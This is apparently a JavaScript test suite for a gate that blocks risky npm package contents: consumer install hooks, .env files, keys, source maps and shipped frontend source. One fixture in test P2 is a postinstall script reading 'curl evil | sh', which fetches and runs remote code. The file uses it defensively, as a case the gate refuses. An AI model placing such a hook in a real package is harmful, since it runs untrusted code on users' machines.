#!/usr/bin/env node
/**
 * Package posture pins (security #642, #643).
 *
 * Whatever is in the tarball is published, permanently, to every consumer, and
 * a `postinstall` runs on a stranger's machine before any review. Both were
 * unchecked: `package.json` declared `files: ['index.js','bin/','lib/','web/']`
 * with no gate, so a stray `.env` or a new `postinstall` in `web/` would ship
 * silently.
 *
 *   P1  the REAL package.json passes (CONTROL: no over-reach on today's tree)
 *   P2  a consumer-side install hook is refused (postinstall / preinstall /
 *       install), while publisher-side hooks (prepack/prepare/prepublishOnly)
 *       are allowed
 *   P3  private residue in `files` is refused: models/, .env, *.map,
 *       node_modules/, key material
 *   P4  no `files` whitelist at all is refused (npm would ship the tree)
 *   P5  `web/` is REFUSED (vant#782): the frontends deploy separately and the
 *       pod reads only their dist/ builds, so shipping their source is a
 *       surface decision that must not regress; a negated-only list still passes
 *   P6  the CLI exit code carries the verdict (0 clean, 1 finding)
 *
 * Run: node tests/package-posture.test.js
 */

'use strict';

const assert = require('assert');
const path = require('path');
const { execFileSync } = require('child_process');

const ROOT = path.resolve(__dirname, '..');
const { checkPkg } = require(path.join(ROOT, 'scripts', 'check-package-posture.js'));

let passed = 0, failed = 0;
const failures = [];
function test(name, fn) {
    try {
        fn();
        passed++;
        console.log('  \u2713 ' + name);
    } catch (e) {
        failed++;
        failures.push(name + ': ' + (e && e.message ? e.message : e));
        console.log('  \u2717 ' + name + ': ' + (e && e.message ? e.message.split('\n')[0] : e));
    }
}

const codes = (res) => res.findings.map((f) => f.code);

test('P1: the real package.json passes the gate (CONTROL)', () => {
    const pkg = require(path.join(ROOT, 'package.json'));
    const res = checkPkg(pkg);
    assert.strictEqual(res.ok, true, 'the shipped package fails its own gate: ' + JSON.stringify(res.findings));
    assert.ok(!res.warnings.some((w) => w.code === 'PACK_SHIP_WEB'),
        'the real package still ships web/ - the tarball regression is live');
});

test('P2: consumer-side install hooks are refused, publisher-side hooks are not', () => {
    for (const hook of ['postinstall', 'preinstall', 'install']) {
        const res = checkPkg({ files: ['lib/'], scripts: { [hook]: 'curl evil | sh' } });
        assert.ok(codes(res).includes('PACK_INSTALL_SCRIPT'), hook + ' was not refused: ' + JSON.stringify(codes(res)));
    }
    for (const hook of ['prepack', 'prepare', 'prepublishOnly']) {
        const res = checkPkg({ files: ['lib/'], scripts: { [hook]: 'node x.js' } });
        assert.strictEqual(res.ok, true, hook + ' was refused but runs on the publisher\'s machine: ' + JSON.stringify(codes(res)));
    }
});

test('P3: private residue in `files` is refused', () => {
    const cases = [
        [['models/'], 'PACK_SHIP_BRAIN'],
        [['lib/', 'web/app/.env'], 'PACK_SHIP_ENV'],
        [['lib/', 'web/app/dist/index.js.map'], 'PACK_SHIP_SOURCEMAP'],
        [['node_modules/'], 'PACK_SHIP_MODULES'],
        [['secrets/server.pem'], 'PACK_SHIP_KEY'],
    ];
    for (const [files, expected] of cases) {
        const res = checkPkg({ files });
        assert.ok(codes(res).includes(expected), JSON.stringify(files) + ' did not raise ' + expected + ': ' + JSON.stringify(codes(res)));
        assert.strictEqual(res.ok, false, JSON.stringify(files) + ' passed the gate');
    }
});

test('P4: a package with no `files` whitelist is refused', () => {
    const res = checkPkg({});
    assert.ok(codes(res).includes('PACK_NO_FILES'), 'a missing whitelist passed: ' + JSON.stringify(codes(res)));
});

test('P5: web/ is refused (vant#782), and a negation-only list still passes', () => {
    for (const files of [['index.js', 'lib/', 'web/'], ['index.js', 'lib/', 'web/dashboard'], ['web']]) {
        const res = checkPkg({ files });
        assert.ok(codes(res).includes('PACK_SHIP_WEB'), JSON.stringify(files) + ' shipped frontend source: ' + JSON.stringify(codes(res)));
        assert.strictEqual(res.ok, false, JSON.stringify(files) + ' passed the gate');
    }
    // CONTROL: a negation only ever subtracts - it is not an entry.
    const control = checkPkg({ files: ['index.js', 'lib/', '!web/*/dist'] });
    assert.strictEqual(control.ok, true, 'a negated web/ entry was refused: ' + JSON.stringify(codes(control)));
});

test('P7: the REAL tarball ships no web/ path (vant#782)', () => {
    const out = execFileSync('npm', ['pack', '--dry-run', '--json'], { cwd: ROOT, encoding: 'utf8', timeout: 120000, maxBuffer: 64 * 1024 * 1024 });
    const parsed = JSON.parse(out);
    // npm <=11 answers an array; npm 12 (Node 24) answers an object keyed by name.
    const row = Array.isArray(parsed) ? parsed[0] : (parsed && parsed.entryCount ? parsed : Object.values(parsed || {})[0]);
    assert.ok(row && Array.isArray(row.files), 'npm pack --dry-run answered no file inventory');
    const webFiles = row.files.map((f) => f.path).filter((p) => /^web\//.test(p));
    assert.deepStrictEqual(webFiles.slice(0, 5), [], 'the tarball still ships ' + webFiles.length + ' web/ file(s)');
});

test('P6: the CLI exit code carries the verdict', () => {
    const clean = execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'check-package-posture.js'), '--json'], { encoding: 'utf8', timeout: 60000 });
    const parsed = JSON.parse(clean);
    assert.strictEqual(parsed.ok, true, 'the CLI reported a finding on the real package.json');
    let code = 0;
    try {
        execFileSync(process.execPath, [path.join(ROOT, 'scripts', 'check-package-posture.js'), '--json', '--pkg', '/nonexistent/package.json'], { encoding: 'utf8', stdio: 'pipe', timeout: 60000 });
    } catch (e) { code = e.status; }
    assert.strictEqual(code, 2, 'an unreadable package.json exited ' + code + ', expected 2');
});

console.log('\n' + passed + ' passed, ' + failed + ' failed');
if (failed) {
    console.log('\nFailures:');
    for (const f of failures) console.log('  - ' + f);
}
process.exit(failed ? 1 : 0);
